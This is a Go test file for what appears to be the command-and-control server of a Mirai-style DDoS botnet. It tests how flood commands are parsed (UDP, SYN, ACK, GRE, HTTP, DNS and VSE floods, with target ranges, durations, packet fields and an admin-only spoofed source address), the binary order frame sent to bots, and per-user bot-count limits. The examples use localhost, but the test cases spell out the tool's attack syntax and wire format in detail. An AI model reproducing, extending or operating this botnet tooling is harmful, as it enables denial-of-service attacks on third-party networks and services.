package main

import (
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
)

func mustParseAttack(t *testing.T, cmd string, admin int, limits AttackLimits) *Attack {
	t.Helper()
	atk, err := NewAttackWithLimits(cmd, admin, limits)
	if err != nil {
		t.Fatalf("NewAttackWithLimits(%q): %v", cmd, err)
	}
	return atk
}

func TestNewAttackParsesValidUDPCommand(t *testing.T) {
	atk := mustParseAttack(t, "udp 127.0.0.1 30 len=64 rand=true dport=53 source=127.0.0.2", 1, DefaultAttackLimits())
	if atk.Duration != 30 || atk.Type != 0 {
		t.Errorf("duration/type = %d/%d, want 30/0", atk.Duration, atk.Type)
	}
	if len(atk.Targets) != 1 {
		t.Fatalf("targets = %v, want one target", atk.Targets)
	}
	if bits, ok := atk.Targets[0x7f000001]; !ok || bits != 32 {
		t.Errorf("targets = %v, want 127.0.0.1/32", atk.Targets)
	}
	wantFlags := map[uint8]string{0: "64", 1: "1", 7: "53", 25: "127.0.0.2"}
	for id, want := range wantFlags {
		if got := atk.Flags[id]; got != want {
			t.Errorf("flag %d = %q, want %q", id, got, want)
		}
	}
}

func TestNewAttackDurationCaps(t *testing.T) {
	limits := DefaultAttackLimits()
	if _, err := NewAttackWithLimits("udp 127.0.0.1 300", 0, limits); err != nil {
		t.Errorf("duration 300 rejected with default limit 300: %v", err)
	}
	for _, cmd := range []string{
		"udp 127.0.0.1 0",
		"udp 127.0.0.1 301",
		"udp 127.0.0.1 -1",
		"udp 127.0.0.1 abc",
		"udp 127.0.0.1 4294967296",
	} {
		if _, err := NewAttackWithLimits(cmd, 0, limits); err == nil {
			t.Errorf("%q accepted, want error", cmd)
		}
	}
	custom := limits
	custom.MaxDuration = 10
	if _, err := NewAttackWithLimits("udp 127.0.0.1 11", 0, custom); err == nil {
		t.Error("duration above custom cap accepted")
	}
	if _, err := NewAttackWithLimits("udp 127.0.0.1 10", 0, custom); err != nil {
		t.Errorf("duration at custom cap rejected: %v", err)
	}
}

func TestNewAttackTargetParsingAndValidation(t *testing.T) {
	atk := mustParseAttack(t, "udp 127.0.0.1/32,10.0.0.0/8,0.0.0.0/0 5", 0, DefaultAttackLimits())
	if len(atk.Targets) != 3 {
		t.Fatalf("targets = %v, want 3", atk.Targets)
	}
	if atk.Targets[0x7f000001] != 32 || atk.Targets[0x0a000000] != 8 || atk.Targets[0] != 0 {
		t.Errorf("unexpected target masks: %v", atk.Targets)
	}

	bad := []string{
		"udp 127.0.0.1/33 5",
		"udp 127.0.0.1/999 5",
		"udp 127.0.0.1/-1 5",
		"udp 127.0.0.1/abc 5",
		"udp 127.0.0.1/24/1 5",
		"udp ::1 5",
		"udp 2001:db8::1/64 5",
		"udp 127.0.0.1,,127.0.0.2 5",
		"udp 999.1.1.1 5",
		"udp not-an-ip 5",
	}
	for _, cmd := range bad {
		if _, err := NewAttackWithLimits(cmd, 0, DefaultAttackLimits()); err == nil {
			t.Errorf("%q accepted, want error", cmd)
		}
	}

	tooMany := make([]string, 256)
	for i := range tooMany {
		tooMany[i] = "127.0.0.1"
	}
	if _, err := NewAttackWithLimits("udp "+strings.Join(tooMany, ",")+" 5", 0, DefaultAttackLimits()); err == nil {
		t.Error("256 targets accepted, want error")
	}
	dup := mustParseAttack(t, "udp 127.0.0.1,127.0.0.1 5", 0, DefaultAttackLimits())
	if len(dup.Targets) != 1 {
		t.Errorf("duplicate targets were not collapsed: %v", dup.Targets)
	}
}

func TestNewAttackFlagValidation(t *testing.T) {
	valid := []string{
		"udp 127.0.0.1 5 len=0 rand=0 ttl=255 tos=255 ident=65535 sport=65535 dport=0",
		"udp 127.0.0.1 5 rand=true df=false",
		"ack 127.0.0.1 5 seqnum=4294967295 acknum=0 ack=true",
		"syn 127.0.0.1 5 syn=1 urg=0 psh=1 rst=0 fin=0",
		"greip 127.0.0.1 5 gcip=1",
		"http 127.0.0.1 5 domain=example.com dport=80 method=GET postdata=abc path=/x conns=2",
		"dns 127.0.0.1 5 domain=sub.example.com dhid=65535",
		"vse 127.0.0.1 5 sport=1 ttl=64",
	}
	for _, cmd := range valid {
		if _, err := NewAttackWithLimits(cmd, 1, DefaultAttackLimits()); err != nil {
			t.Errorf("%q rejected: %v", cmd, err)
		}
	}

	invalid := []string{
		"udp 127.0.0.1 5 len=65536",
		"udp 127.0.0.1 5 rand=2",
		"udp 127.0.0.1 5 rand=yes",
		"udp 127.0.0.1 5 tos=256",
		"udp 127.0.0.1 5 ttl=-1",
		"udp 127.0.0.1 5 ident=abc",
		"udp 127.0.0.1 5 sport=65536",
		"udp 127.0.0.1 5 dport=",
		"udp 127.0.0.1 5 dhid=70000",
		"ack 127.0.0.1 5 seqnum=4294967296",
		"ack 127.0.0.1 5 acknum=-1",
		"udp 127.0.0.1 5 source=not-an-ip",
		"udp 127.0.0.1 5 source=::1",
		"udp 127.0.0.1 5 domain=example.com",
		"http 127.0.0.1 5 domain=\"bad domain\"",
		"http 127.0.0.1 5 method=\"GE T\"",
		"http 127.0.0.1 5 method=GETTINGSOMETHINGLONG",
		"http 127.0.0.1 5 path=relative",
		"http 127.0.0.1 5 path=\"/a b\"",
		"http 127.0.0.1 5 postdata=\"a\tb\"",
		"http 127.0.0.1 5 conns=0",
		"http 127.0.0.1 5 conns=1025",
		"udp 127.0.0.1 5 nosuchflag=1",
		"udp 127.0.0.1 5 dport",
		"udp 127.0.0.1 5 =1",
		"udp 127.0.0.1 5 dport=1 dport=2",
		"udp 127.0.0.1 5 dport=1 extra",
		"udp 127.0.0.1 5 dport=\"unterminated",
	}
	for _, cmd := range invalid {
		if _, err := NewAttackWithLimits(cmd, 1, DefaultAttackLimits()); err == nil {
			t.Errorf("%q accepted, want error", cmd)
		}
	}

	if _, err := NewAttackWithLimits("udp 127.0.0.1 5 source=127.0.0.2", 0, DefaultAttackLimits()); err == nil {
		t.Error("non-admin was allowed to use the source flag")
	}
}

func TestNewAttackCommandLengthLimit(t *testing.T) {
	limits := DefaultAttackLimits()
	long := "udp 127.0.0.1 5 path=" + strings.Repeat("a", 1024)
	if _, err := NewAttackWithLimits(long, 1, limits); err == nil {
		t.Error("oversized command accepted")
	}
}

func TestNewAttackHelpAndNames(t *testing.T) {
	if _, err := NewAttackWithLimits("?", 0, DefaultAttackLimits()); err == nil || !strings.Contains(err.Error(), "Available attack list") {
		t.Errorf("? help error = %v", err)
	}
	for name := range attackInfoLookup {
		_, err := NewAttackWithLimits("?", 0, DefaultAttackLimits())
		if err == nil || !strings.Contains(err.Error(), name+":") {
			t.Errorf("attack list help missing %q: %v", name, err)
		}
	}
	if _, err := NewAttackWithLimits("udp ?", 0, DefaultAttackLimits()); err == nil || !strings.Contains(err.Error(), "Comma delimited") {
		t.Errorf("target help error = %v", err)
	}
	if _, err := NewAttackWithLimits("udp 127.0.0.1 ?", 0, DefaultAttackLimits()); err == nil || !strings.Contains(err.Error(), "Duration") {
		t.Errorf("duration help error = %v", err)
	}
	if _, err := NewAttackWithLimits("udp 127.0.0.1 5 ?", 0, DefaultAttackLimits()); err == nil || !strings.Contains(err.Error(), "Valid flags") {
		t.Errorf("flag help error = %v", err)
	}
	if _, err := NewAttackWithLimits("notatype 127.0.0.1 5", 0, DefaultAttackLimits()); err == nil || !strings.Contains(err.Error(), "not a valid attack") {
		t.Errorf("unknown attack error = %v", err)
	}
	if _, err := NewAttackWithLimits("", 0, DefaultAttackLimits()); err == nil {
		t.Error("empty command accepted")
	}
}

func TestNewAttackQuotedFlagValues(t *testing.T) {
	atk := mustParseAttack(t, `http 127.0.0.1 5 method=POST postdata="a=b c" path="/search?q=1"`, 0, DefaultAttackLimits())
	if got := atk.Flags[21]; got != "a=b c" {
		t.Errorf("postdata = %q, want %q", got, "a=b c")
	}
	if got := atk.Flags[22]; got != "/search?q=1" {
		t.Errorf("path = %q, want %q", got, "/search?q=1")
	}
}

func TestBuildFrameLayoutAndDeterminism(t *testing.T) {
	atk := mustParseAttack(t, "udp 127.0.0.1 30 len=64 rand=true dport=53 source=127.0.0.2", 1, DefaultAttackLimits())
	frame, err := atk.Build()
	if err != nil {
		t.Fatalf("Build: %v", err)
	}

	var payload bytes.Buffer
	_ = binary.Write(&payload, binary.BigEndian, uint32(30))
	payload.WriteByte(0) // type udp
	payload.WriteByte(1) // target count
	payload.Write([]byte{127, 0, 0, 1, 32})
	payload.WriteByte(4) // flag count
	payload.Write([]byte{0, 2, '6', '4'})
	payload.Write([]byte{1, 1, '1'})
	payload.Write([]byte{7, 2, '5', '3'})
	payload.Write([]byte{25, 9, '1', '2', '7', '.', '0', '.', '0', '.', '2'})

	want := make([]byte, 2, 2+payload.Len())
	binary.BigEndian.PutUint16(want, uint16(payload.Len()+2))
	want = append(want, payload.Bytes()...)
	if !bytes.Equal(frame, want) {
		t.Fatalf("frame mismatch\n got: %x\nwant: %x", frame, want)
	}
	if got := binary.BigEndian.Uint16(frame[:2]); int(got) != len(frame) {
		t.Errorf("length prefix = %d, frame len = %d", got, len(frame))
	}
	for i := 0; i < 10; i++ {
		again, err := atk.Build()
		if err != nil {
			t.Fatalf("Build: %v", err)
		}
		if !bytes.Equal(frame, again) {
			t.Fatalf("Build is not deterministic:\n%x\n%x", frame, again)
		}
	}
}

func TestBuildRejectsInvalidAttacks(t *testing.T) {
	cases := []*Attack{
		nil,
		{Duration: 0, Type: 0, Targets: map[uint32]uint8{0x7f000001: 32}},
		{Duration: 3601, Type: 0, Targets: map[uint32]uint8{0x7f000001: 32}},
		{Duration: 5, Type: 99, Targets: map[uint32]uint8{0x7f000001: 32}},
		{Duration: 5, Type: 0, Targets: map[uint32]uint8{}},
		{Duration: 5, Type: 0, Targets: map[uint32]uint8{0x7f000001: 33}},
		{Duration: 5, Type: 0, Targets: map[uint32]uint8{0x7f000001: 32}, Flags: map[uint8]string{8: "example.com"}},
		{Duration: 5, Type: 0, Targets: map[uint32]uint8{0x7f000001: 32}, Flags: map[uint8]string{7: "70000"}},
	}
	for i, atk := range cases {
		if _, err := atk.Build(); err == nil {
			t.Errorf("case %d: Build succeeded, want error", i)
		}
	}
}

func TestBuildTargetAndFlagOrderIsSorted(t *testing.T) {
	a := &Attack{
		Duration: 5,
		Type:     0,
		Targets:  map[uint32]uint8{0x0a000001: 32, 0x7f000001: 32, 0x0a000000: 8},
		Flags:    map[uint8]string{7: "53", 0: "64"},
	}
	b := &Attack{
		Duration: 5,
		Type:     0,
		Targets:  map[uint32]uint8{0x7f000001: 32, 0x0a000000: 8, 0x0a000001: 32},
		Flags:    map[uint8]string{0: "64", 7: "53"},
	}
	fa, err := a.Build()
	if err != nil {
		t.Fatal(err)
	}
	fb, err := b.Build()
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(fa, fb) {
		t.Fatalf("Build depends on map iteration order:\n%x\n%x", fa, fb)
	}
}

func TestValidateAttackBotCount(t *testing.T) {
	cfg := &Config{MaxBotsPerAttack: 100}
	cases := []struct {
		userMax   int
		requested int
		wantErr   bool
	}{
		{5, 5, false},
		{5, 1, false},
		{5, 6, true},
		{5, -1, true}, // limited users cannot request all bots
		{5, 0, true},
		{-1, 100, false},
		{-1, 101, true},
		{-1, -1, false},
		{-1, 0, true},
		{-1, -2, true},
		{0, 0, true},
	}
	for _, tc := range cases {
		err := validateAttackBotCount(cfg, tc.userMax, tc.requested)
		if (err != nil) != tc.wantErr {
			t.Errorf("validateAttackBotCount(userMax=%d, requested=%d) err=%v, wantErr=%v",
				tc.userMax, tc.requested, err, tc.wantErr)
		}
	}
}
